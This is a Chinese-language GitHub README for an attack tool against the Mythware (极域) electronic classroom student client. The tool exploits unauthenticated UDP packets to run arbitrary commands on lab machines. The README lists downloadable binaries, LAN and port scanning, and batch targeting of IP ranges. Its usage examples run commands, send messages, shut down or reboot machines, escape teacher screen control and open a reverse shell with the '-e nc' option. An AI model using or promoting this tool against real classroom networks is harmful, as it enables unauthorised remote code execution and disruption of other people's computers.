
# 极域电子教室 UDP 重放攻击工具

[![GitHub stars](https://img.shields.io/github/stars/dyyxxhh/Jiyu_udp_attack)](https://github.com/dyyxxhh/Jiyu_udp_attack/stargazers) [![GitHub forks](https://img.shields.io/github/forks/dyyxxhh/Jiyu_udp_attack)](https://github.com/dyyxxhh/Jiyu_udp_attack/network) [![GitHub release](https://img.shields.io/github/release/dyyxxhh/Jiyu_udp_attack.svg)](https://github.com/dyyxxhh/Jiyu_udp_attack/releases/latest)

> 因为极域的学生端没有对接收到的 UDP 包做身份验证，导致了我们可以构造特定的数据包让学生端来执行，从而实现命令执行攻击机房内上线的任意学生端机器。

📢 **Telegram 频道**: [https://t.me/lsmrpd](https://t.me/lsmrpd)

---

## v2.0 - Go 跨平台重构版（推荐）

使用 Go 语言全面重构，**无需 Python 环境**，下载即用。

### 特性
- 🖥️ **交互式中文菜单** - 终端输入数字即可操作，无需记忆命令行参数
- 🌐 **跨平台支持** - 同时支持 Windows (amd64/386) 和 Linux (amd64/arm64)
- 🔍 **局域网探测** - 自动扫描局域网内活跃 IP 及计算机名，定位目标靶机
- 🎯 **端口扫描** - UDP 极域协议探测 + TCP 连接探测，精准定位学生端监听端口
- 📦 **单文件分发** - 编译为独立可执行文件，零依赖

### 下载

前往 [Releases](https://github.com/dyyxxhh/Jiyu_udp_attack/releases/latest) 下载对应平台的可执行文件。

| 文件 | 平台 |
|------|------|
| `jiyu_attack_windows_amd64.exe` | Windows 64位 |
| `jiyu_attack_windows_386.exe` | Windows 32位 |
| `jiyu_attack_linux_amd64` | Linux 64位 x86 |
| `jiyu_attack_linux_arm64` | Linux 64位 ARM |

### 使用方法

直接运行可执行文件，进入交互式菜单：

```
==================== 极域 UDP 攻击工具 (Go 跨平台版) ====================
1. 发送消息 (-msg)
2. 执行命令 (-c)
3. 高级选项 (-e) [r: 重启, s: 关机, g: 获取信息, break: 脱离控制, continue: 恢复控制]
4. 局域网探测 - 列出局域网内活跃 IP 及计算机名
5. 端口扫描 - 探测指定 IP 上的极域学生端监听端口
6. 退出程序
=========================================================================
请输入您的选择 (1-6):
```

#### IP 地址格式支持
- 单个 IP：`192.168.80.12`
- IP 范围：`192.168.80.10-56`
- C 段：`192.168.80.1/24`

### 从源码编译

```bash
cd go_version
chmod +x build.sh
./build.sh
```

编译产物位于 `release/` 目录。

---

## 旧版 Python 脚本

> 仍可使用，但推荐使用上方的 Go 版本。

### 运行环境
- Python3

### 命令行用法
```
python Jiyu_udp_attack.py [-h] -ip IP [-p P] [-msg MSG] [-c C] [-l L] [-t T] [-e {r,s,g,nc,break,continue}]

参数说明:
  -ip IP       目标 IP 地址
  -p P         监听端口，默认 4705
  -msg MSG     发送消息，如 -msg "HelloWord!"
  -c C         执行命令，如 -c "cmd.exe /c ipconfig"
  -l L         循环次数，默认 1
  -t T         循环间隔(秒)，默认 22
  -e           高级选项: r(重启) s(关机) g(获取信息) nc(反弹shell) break(脱离控制) continue(恢复控制)
```

### 使用示例

```bash
# 获取内网 IP 及监听端口
python Jiyu_udp_attack.py -e g

# 脱离屏幕控制 (需管理员权限)
python Jiyu_udp_attack.py -e break

# 恢复屏幕控制
python Jiyu_udp_attack.py -e continue

# 发送消息
python Jiyu_udp_attack.py -ip 192.168.80.12 -msg "hello,baby!"

# 执行命令 (批量)
python Jiyu_udp_attack.py -ip 192.168.80.12-137 -c calc.exe

# 反弹 shell
python Jiyu_udp_attack.py -ip 192.168.80.12 -e nc

# 关机 / 重启
python Jiyu_udp_attack.py -ip 192.168.80.12 -e s
python Jiyu_udp_attack.py -ip 192.168.80.12 -e r

# 循环发送
python Jiyu_udp_attack.py -ip 192.168.80.23/24 -msg "hello,baby!" -l 3 -t 50
```
